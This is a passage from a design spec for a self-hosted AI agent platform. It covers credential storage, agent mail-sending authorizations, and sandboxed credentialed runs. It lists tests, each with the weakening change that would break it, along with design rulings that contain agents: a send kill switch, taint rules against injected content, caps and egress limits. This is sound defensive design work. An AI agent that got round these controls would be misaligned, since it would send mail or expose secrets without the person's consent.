- `a_task_send_sends_the_approved_text_byte_for_byte` — let a model reword it at send time.
- `a_reply_from_the_third_party_to_a_persons_mailbox_is_never_answered_automatically` — re-arm the
  authorization on a reply.
- `pause_sending_blocks_a_due_task_send` — exempt task sends from the kill switch.
- `revoke_before_the_deadline_prevents_the_send` — check the state when the job was scheduled only.
- `a_task_send_counts_against_the_d1_caps` — exempt it.
- `a_restart_at_the_deadline_sends_once` — record the send after the provider call, outside the
  transaction.
- `the_person_is_notified_after_each_task_send` — skip the notice.

Tokens and hosts:
- `two_turns_refreshing_at_once_make_one_refresh_call` — drop the advisory lock.
- `a_rotated_refresh_token_is_saved_before_the_access_token_is_used` — commit after use.
- `invalid_grant_sets_needs_reconnect_and_is_not_retried` — classify it as transient.
- `granted_scopes_not_requested_scopes_are_recorded` — store the requested list.
- `an_unverified_email_in_the_id_token_is_refused` — skip `email_verified`.
- `a_removed_connection_is_revoked_at_the_provider_even_when_the_first_attempt_fails` — delete the blob before
  the revoke.
- `removing_one_of_two_connections_to_one_google_account_does_not_revoke_the_grant` — revoke on every removal.
- `revoke_sends_the_token_in_the_body_not_the_query` — build `?token=`.
- `a_connection_host_resolving_to_a_private_address_is_refused` — use a plain `HttpClient`.
- `an_imap_server_that_drops_starttls_gets_no_password` — allow a plaintext fallback (N-12).
- `jmap_session_urls_outside_the_recorded_hosts_are_refused` — trust the session object.
- `a_provider_error_never_echoes_its_body_or_the_token` — rethrow the inner exception.
- `no_span_or_log_line_carries_an_account_address` — tag the span with `Account`.

Credentialed runs (C6, C7):
- `a_placeholder_is_swapped_only_in_headers` — swap in bodies too (m-14).
- `a_placeholder_is_swapped_only_for_its_hosts` — swap for any host (m-14).
- `an_unknown_placeholder_is_blocked` — pass it through.
- `a_run_reaches_only_its_secrets_hosts_on_443` — reuse the workspace's package allowlist.
- `every_credentialed_run_mounts_the_workspace_read_only` — mount read-write in private rooms.
- `a_real_value_reaches_only_an_approved_script_by_hash` — approve by script path.
- `the_secret_is_in_env_not_argv_and_the_container_is_gone_after` — pass via argv; keep the container.
- `an_earlier_process_cannot_read_the_runs_environ` — run in the long-lived workspace container.
- `removing_a_connection_mid_run_removes_the_container` — revoke only the stored blob.
- `run_output_echoing_the_token_is_scrubbed` — scrub with the speaker's set but not the run's minted set.

### Live checks on APPSVR2 (throwaway accounts)

S1, then: the wizard against today's console; an unticked scope shows its gap; a revoke at
myaccount.google.com shows Reconnect within a day; a Gmail app password over IMAP; a read-only Fastmail token
if available; Connect on a phone (PWA) at home on Wi-Fi and the paste-back mode; and with OTLP pointed at a
local collector, the exported spans and container logs grepped for a seeded value and the account address.

## 13. Changes to earlier specs

- **Deployment §5:** the backup set drops the Data Protection ring, adds a `KekId` index and excludes the key
  directory from "the configuration"; restore asks for recovery keys. The round-trip test reads a model key
  with the recovery key.
- **Deployment §6:** the KEK is a new install secret outside the environment file; "the key ring is in every
  backup set" is replaced by §1; the wrapping option becomes `IKeyWrap`; hashed tokens (§8) join step 8.
- **Dev workspaces §6:** "credentials inside a workspace" stays an anti-goal; credentialed runs use one-shot
  containers and the new per-run egress (§7), not the workspace's gate. Its write-egress credentials are
  "encrypted with the Data Protection key ring": now `SecretBox` (M-14).
- **Dev workspaces §7:** previews on a registrable domain other than `PublicUrl`'s (§3).
- **Main design §8:** "per call" for MCP servers means per turn at most (§7).

## 14. Prior art

From two web research reports of 2026-11-15 (`.superpowers/research/secrets-harnesses-A.md`,
`secrets-platforms-B.md`); vendor and third-party claims are evidence, and unconfirmed ones are in S1.

| Idea (where seen) | Verdict | Where it landed |
|---|---|---|
| Agent-requested secret card, value straight to the store (OpenHands, OpenClaw) | **Adopt**, staged | §3b for connections now; §3d for text and files with C6, with catalog hosts and a server-rendered half because model text can phish. |
| Bound connect page on our own origin (MCP URL-mode elicitation; the COAT fix) | **Adopt** | §3c; setup links only to signed-in members. |
| Tools declare secrets; the host injects them, never as parameters (Arcade, Hermes, Claude plug-ins) | **Adopt** | Built-in tools by capability; extensions by `requires_secrets`; run tools take names only. |
| Credential-free sandbox, placeholder swap at egress (Claude cloud, OpenClaw, Infisical, TRM Labs) | **Adopt as the default for runs** | §7, C6, before real values (C7). |
| Write-only store, hashed keys, envelope encryption, rotation (Composio's May 2026 remediation; Nango can't rotate) | **Adopt**; soft delete **rejected** | §1, §8; removal revokes upstream, so a recoverable copy is only something to steal. |
| Shared rooms: ask the owner before a personal credential, attribute it (Claude Tag) | **Adapt** | §7 and the member-grants spec: personal reads stay in private chats; another member's need goes to the owner as a grant request; one owner per credential. |
| Explicit, expiring delegation; run-scoped short-lived tokens (Vault leases, Pipedream) | **Adapt** | Member grants (own spec) with fixed field sets and owner approval; `RunGrant`; access tokens only. |
| Published, never-verified Google client for a household (Home Assistant) | **Adopt** | §3g. |
| Secrets in chat scrubbed afterwards; disconnect without upstream revoke | **Reject** | §3f, §2. |

## 15. Rulings

Each: the ruling, why, and the cost if wrong.

1. **Clean is defined, taint is the rest, derived like `ReadPrivate`; send has no "allow for this reply"**
   (C-1). Why: per-turn taint was laundered by the next message. Cost if wrong: more cards on long agentic
   sessions; recoverable by adding narrow pure-tool declarations.
2. **Sharing between members is by grants with fixed field sets, in their own spec; the core ships only the
   hook; full mail delegation is deferred; every resolver branch carries the root-initiator check** (C-2).
   Why: a mailbox holds reset links, so shared mail read is account takeover. Cost if wrong: households wait
   for C5a.
3. **Credentialed runs are off until per-run egress is designed and built as its own component; placeholders
   ship before real values; every credentialed run mounts the workspace read-only** (C-3). Why: dev §6 is not
   a data barrier and a host is not a tenant. Cost if wrong: HTTPS scripts wait for C6, signed-request
   scripts for C7, IMAP scripts for the mail-ports row (parked question P2).
4. **Step-up is its own milestone (C2a), action-bound** (I-2; its window is dial D2). Why: it guards the listed
   actions and didn't exist (m-1). Cost if wrong: one extra passkey tap per rare action.
5. **C1 is split into C0, C1a and C1b, and C1b works on today's compose install with `keys.sh`** (I-11). Why:
   the CLI, installer and restore don't exist. Cost if wrong: a little script later replaced by the CLI.
6. **C2 is split into step-up, connection plus mail read, and a `connect:`-only card; text and file cards move
   to C6** (I-13). Why: nothing can use a held value before C6. Cost if wrong: an API key for a script waits
   for C6.
7. **Every connection client uses `GuardedConnector` and recorded hosts; LAN servers need an admin allowlist**
   (I-5). Why: the core sits on the database and sandbox networks. Cost if wrong: one admin step for a LAN
   mail server.
8. **The scrub set is per turn (speaker, circle, run), not install-wide** (I-9). Why: no plaintext cache, no
   guessing oracle, no censorship by boilerplate. Cost if wrong: a value leaked into another person's turn
   isn't scrubbed there; that turn could only have it through a bug the resolver tests pin.
9. **The Data Protection ring leaves the backup set; the KEK is backed up only as the recovery key the
   operator types back at creation.** Why: a backup must not forge cookies or decrypt secrets. Cost if wrong:
   a restore signs everyone out; a lost recovery key means reconnecting.
10. **Personal connection reads are private-chat-only in v1** (N-5). Why: the reader withholds a
    `Person(owner)` result from the model when anyone else is in the audience, so a shared-room read can't
    work without a new turn rule; grants cover the shared cases. Cost if wrong: "check my mail" in a family
    room gets "ask me privately" (Question 2 asks Jeff).
11. **The root initiator comes from a real `InitiatedBy` carried on the wire; the resolver refuses a context
    without one** (N-4). Why: today it is a constant that would fail open when jobs arrive. Cost if wrong: a
    wire field and four construction sites.
12. **S1 starts now.** Why: it needs over a week of wall-clock time and decides the wizard. Cost if wrong: a
    throwaway Google project.
13. **Owner-own risk is a dial, not a ban** (owner stance, §5a). Why: the human is accountable for their
    agent, and hard bans made the product less capable than what people run today. Cost if wrong: a person
    who raises a dial knowingly takes on that risk for their own resources; the floors protect everyone else.
14. **The spec is split by readiness** (review 3). Why: C0–C2 were ready while grants and agent mailboxes
    were not; one file kept growing. Cost if wrong: three files to keep consistent through the §7 hooks.

**Owner's second round (2026-11-15), recorded as rulings.**
15. **Task send authorizations (§5b) let a person authorize one narrow, conditional send to a third party in
    advance** (owner: "I would want to be able to authorize exceptions"). Why: every send asking is right for
    other people, and an explicit, scoped instruction is the person accepting that one send's risk. Cost if
    wrong: a person who approves one sends one follow-up they later regret; the terms, caps and the code-only
    condition keep it from being anything more.
16. **Confirmation wording is plain and first-person** ("My agent may email me without asking"). Why: the
    person reads what they are agreeing to in their own voice. Cost if wrong: wording changes, nothing else;
    it will be changed if it reads wrong in practice.
17. **D4's real-value wall holds for members who aren't admins in v1**: real values only to an admin-approved
    script by hash, and the per-run-card level for improvised commands is offered to admins only. Why: the
    owner accepted it for v1. Cost if wrong: a member who wants a real value in a one-off command asks an
    admin to approve a script.
18. **D2: per action by default; a 5-minute window is the optional raised level, and also applies during the
    guided first-time setup of a connection** (owner to confirm the setup part). The setup window covers
    only that one connection's add, widen and replace steps inside the wizard, ends when the wizard does, and
    never covers raising a dial or a circle action; that keeps review 1's I-2 finding (no window a stolen
    cookie can ride across actions) for everything else. Cost if wrong: one fewer passkey tap during setup,
    or a stolen cookie inside a live wizard changes that one connection.
19. **"Never an automatic reply to the third party's answer" is a floor for person-owned mailboxes only; from
    an agent's own mailbox the agent may converse with an outside party under the keeper's reply dial and the
    agent-mailbox spec's floors; loop protection and rate limits are floors in both** (owner). Why: a
    person's mailbox speaks as the person, while an agent mailbox exists to talk to outsiders (customer
    service later). Cost if wrong: none for person mailboxes; for agent mailboxes, the cost stated in that
    spec's send ruling.
20. **Exact text first: v1 task send authorizations send only the text approved on the card; "write it fresh
    at send time" is a deferred extension with its conditions recorded** (owner). Why: the person approves the
    words that will go out, and no model runs at send time. Cost if wrong: a follow-up reads exactly as
    approved even if circumstances changed; the person can revoke and approve a new one.

## Questions for Jeff (core: needed before C0–C4 planning)

**Answered by Jeff, 2026-11-15: all six recommendations accepted as written** ("1. Sending from own mailbox: I think that's
fine. 2. Okay. 3. Agree. 4. Agree. 5. Agree. 6. That works."). They are now rulings: D1 default L0 with L1–L3 offered behind
step-up and acknowledgement; personal connection reads in shared rooms are private-chat-only in v1; D2 per action by default
with an optional 5-minute window for a person's own connections; D3 ask on a shape-only match, exact match of a held secret
never sent; the paste-back flow on `.lan`/`.local` installs pending S1; app passwords offered as the quick start behind an
admin switch that defaults on. The acknowledgement at the end of this section is still open (Jeff has not addressed it).
The text below is kept as asked.

1. **The send dial D1 for a person's own mailbox: default and highest level.** Recommendation: default L0
   (every send asks, jobs included: a job drafts and tells the owner); offer L1 (own address), L2 (named
   addresses) and L3 (allow for this reply, clean turns only) behind step-up and acknowledgement, with the
   floors of §5a. The alternative is no levels in v1 (the earlier "never"). Cost if wrong: a person who
   raises it sends injected mail to addresses they chose, or a morning job can't mail its owner a brief.
2. **Personal connection reads in shared rooms in v1.** Recommendation: private chat only, with member grants
   covering the family calendar and order lookups. Not a dial: other members' privacy is at stake (the turn's
   audience would see the owner's mail). Cost if wrong: "check my mail" in the family room is sent to a
   private chat.
3. **The step-up window dial D2.** Recommendation: default per action; offer a 5-minute window for a person's
   own connections; never for raising a dial or circle actions. Cost if wrong: extra Face ID taps, or a
   stolen session inside the window changes the person's own connections.
4. **The Send-as-text dial D3.** Recommendation: default "ask on a shape-only match"; the raised level stops
   asking; an exact match of a held secret is a floor and never sent. Cost if wrong: a real key sent past a
   skipped warning, or false positives that nag.
5. **`.lan` and `.local` installs (private certificate) and Google.** Recommendation: offer the paste-back
   flow (Desktop client), pending S1, with the wizard saying a real domain is smoother. Cost if wrong: a
   clunky copy-the-address step, or no Google on those installs.
6. **App passwords beside Google OAuth.** Recommendation: offered as the quick start (mail only, whole
   mailbox, trade-off on the card) behind an admin switch that defaults on. Cost if wrong: a whole mailbox
   behind a password Meshstead can't scope, or the painful setup for everyone.

**Answered by Jeff, second round (2026-11-15):** task send authorizations as designed in §5b (ruling 15),
exact text only in v1 (ruling 20), and no automatic replies only for person-owned mailboxes (ruling 19); the
plain first-person confirmation wording (ruling 16); D4's real-value wall for members who aren't admins in v1
(ruling 17); D2's 5-minute window as the starting value, per action by default (ruling 18; the guided-setup
part is **owner to confirm**).

**New question.** **T1. Step-up when approving a task send authorization.** Recommendation: none; a tap on
the card, since every term is shown, the scope is one thread, fixed recipients and at most 5 sends, and the
terms are sealed. The alternative is a passkey per authorization (or covered by D2's window when it is
raised). Cost if wrong: a stolen session can set up a few follow-ups to people the person already wrote to,
which they see in My agent's autonomy and the notice after each send; or a Face ID tap per follow-up.

**Parked in this spec until C6 planning:** P1, the default of dial D5 (held-value lifetime; recommendation as
§5a). P2, dial D4 and when existing mail scripts run unchanged (recommendation: placeholders by default,
clean turns only; real values to approved scripts at C7; IMAP/SMTP scripts at the mail-ports row, which moves
"a Hermes mail script runs unchanged" out of M1c/M3).

**Parked with the other specs:** member grants G1 (the owner's card defaults, with "track this order"), G2
(whether "all orders for N days" ships), G3 (full mail delegation); agent mailbox M1 (the reply dial's
default), M2 (new senders on an allowed domain), M3 (the daily token cap), M4 (calendar data to a domain),
and an acknowledgement (no reply-all).

**For acknowledgement, not a choice.** Whatever model provider an admin configures receives what agents read
from members' mail, since the model must read what it summarises. Members are notified when a provider's
address changes (§9). A per-person model for connection reads is the deferred own-key feature (§11).
